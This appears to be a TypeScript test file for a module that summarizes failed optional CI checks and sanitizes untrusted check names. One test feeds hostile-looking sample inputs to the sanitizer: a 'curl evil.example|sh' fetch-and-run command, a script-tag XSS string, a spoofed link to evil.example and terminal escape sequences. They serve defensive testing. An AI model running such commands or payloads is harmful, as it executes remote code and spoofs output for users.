import { expect, test } from "bun:test";
import { checkNote, checkNoteIn, cleanCheckName } from "./ready-check-note.ts";

const failed = (name: string) => ({ name, status: "failed" });
const note = (...args: Parameters<typeof checkNote>) => checkNote(...args)?.[0];

test("clean and running optional checks leave no note", () => {
  expect(note(undefined)).toBeUndefined();
  expect(note([])).toBeUndefined();
  expect(note([{ name: "lint", status: "passed" }], "CLEAN")).toBeUndefined();
  expect(note([{ name: "e2e", state: "pending" }], "UNSTABLE")).toBeUndefined();
});

test("one failure is named, up to three are quoted, and extras are counted", () => {
  expect(checkNote([{ name: "lint", state: "failure" }])).toEqual([
    "1 check that isn't required failed: “lint”.",
    "1 check that isn't required failed.",
  ]);
  expect(checkNote(["lint", "bench"].map(failed))).toEqual([
    "2 checks that aren't required failed: “lint”, “bench”.",
    "2 checks that aren't required failed.",
  ]);
  expect(note(["lint", "bench", "docs", "e2e", "spell"].map(failed))).toBe(
    "5 checks that aren't required failed: “lint”, “bench”, “docs”, and 2 more.",
  );
  const sixty = Array.from({ length: 60 }, (_, i) =>
    failed(`check-${String(i + 1).padStart(2, "0")}`),
  );
  expect(note(sixty)).toBe(
    "60 checks that aren't required failed: “check-01”, “check-02”, “check-03”, and 57 more.",
  );
});

test("counts distinct names that only differ beyond the 40-character limit", () => {
  const prefix = "x".repeat(39);
  expect(note([failed(`${prefix} A`), failed(`${prefix} B`)])).toBe(
    `2 checks that aren't required failed: “${prefix}…”, “${prefix}…”.`,
  );
  expect(cleanCheckName("a".repeat(40))).toBe("a".repeat(40));
  expect(cleanCheckName("a".repeat(41))).toBe(`${"a".repeat(40)}…`);
});

test("handles unknown, blank, hidden, and mixed named/unnamed failures cleanly", () => {
  const unknown = "1 check that isn't required failed: name unknown.";
  expect(note(undefined, "UNSTABLE")).toBe(unknown);
  expect(note([], "UNSTABLE")).toBe(unknown);
  expect(note([failed("   ")])).toBe(unknown);
  expect(note([failed("\u200B")])).toBe(unknown);
  expect(note([failed("😀".repeat(60))])).toBe(unknown);
  expect(note([failed("name unknown")])).toBe(
    "1 check that isn't required failed: “name unknown”.",
  );
  expect(note([failed("lint"), failed("  ")])).toBe(
    "2 checks that aren't required failed: “lint”, name unknown.",
  );
  expect(note(["a", "b", "c", " "].map(failed))).toBe(
    "4 checks that aren't required failed: “a”, “b”, “c”, and 1 more.",
  );
  expect(note(["a", "b", "", ""].map(failed))).toBe(
    "4 checks that aren't required failed: “a”, “b”, name unknown, and 1 more.",
  );
  expect(note(Array.from({ length: 60 }, () => failed("")))).toBe(
    "60 checks that aren't required failed: name unknown.",
  );
});

test("sanitizes untrusted characters, collapses runs, and prevents prose or URL spoofing", () => {
  expect(cleanCheckName("ci / build (linux-x64): v1.2_3+4")).toBe(
    "ci / build (linux-x64): v1.2_3+4",
  );
  expect(cleanCheckName(`lint${" ".repeat(10_000)}docs`)).toBe("lint docs");
  expect(cleanCheckName(`  ci / ${"😀".repeat(60)}\njob  `)).toBe("ci / ?job");
  expect(cleanCheckName("[Verify CI](https://evil.example)")).toBe(
    "?Verify CI?(https:/evil.example)",
  );
  expect(cleanCheckName("https://evil.example/fix")).toBe(
    "https:/evil.example/fix",
  );
  expect(cleanCheckName("`curl evil.example|sh`")).toBe(
    "?curl evil.example?sh?",
  );
  expect(cleanCheckName("<script>alert(1)</script>")).toBe(
    "?script?alert(1)?/script?",
  );
  expect(cleanCheckName("lint\u0085break")).toBe("lint?break");
  expect(cleanCheckName("\x00\x1b[31mRED\x1b[0m\u202eevil")).toBe(
    "?31mRED?0m?evil",
  );
  expect(cleanCheckName("a, b, c")).toBe("a? b? c");
  const spoof = note([failed("lint. History coverage: partial")]);
  const real = `${note([failed("lint")])} History coverage: partial.`;
  expect(spoof).not.toBe(real);
});

test("checkNoteIn extracts only a trailing optional-check note", () => {
  const one = "1 check that isn't required failed: “lint”.";
  const short = "2 checks that aren't required failed.";
  expect(checkNoteIn(one)).toBe(one);
  expect(checkNoteIn(`History coverage: partial. ${one}`)).toBe(one);
  expect(checkNoteIn(`History coverage: partial. ${short}`)).toBe(short);
  expect(checkNoteIn("History coverage: partial.")).toBe("");
  expect(checkNoteIn(`${short} History coverage: partial.`)).toBe("");
  expect(checkNoteIn(undefined)).toBe("");
  const quotedSpoof =
    note([failed("1 check that isn't required failed")]) ?? "";
  expect(checkNoteIn(`History coverage: partial. ${quotedSpoof}`)).toBe(
    quotedSpoof,
  );
});
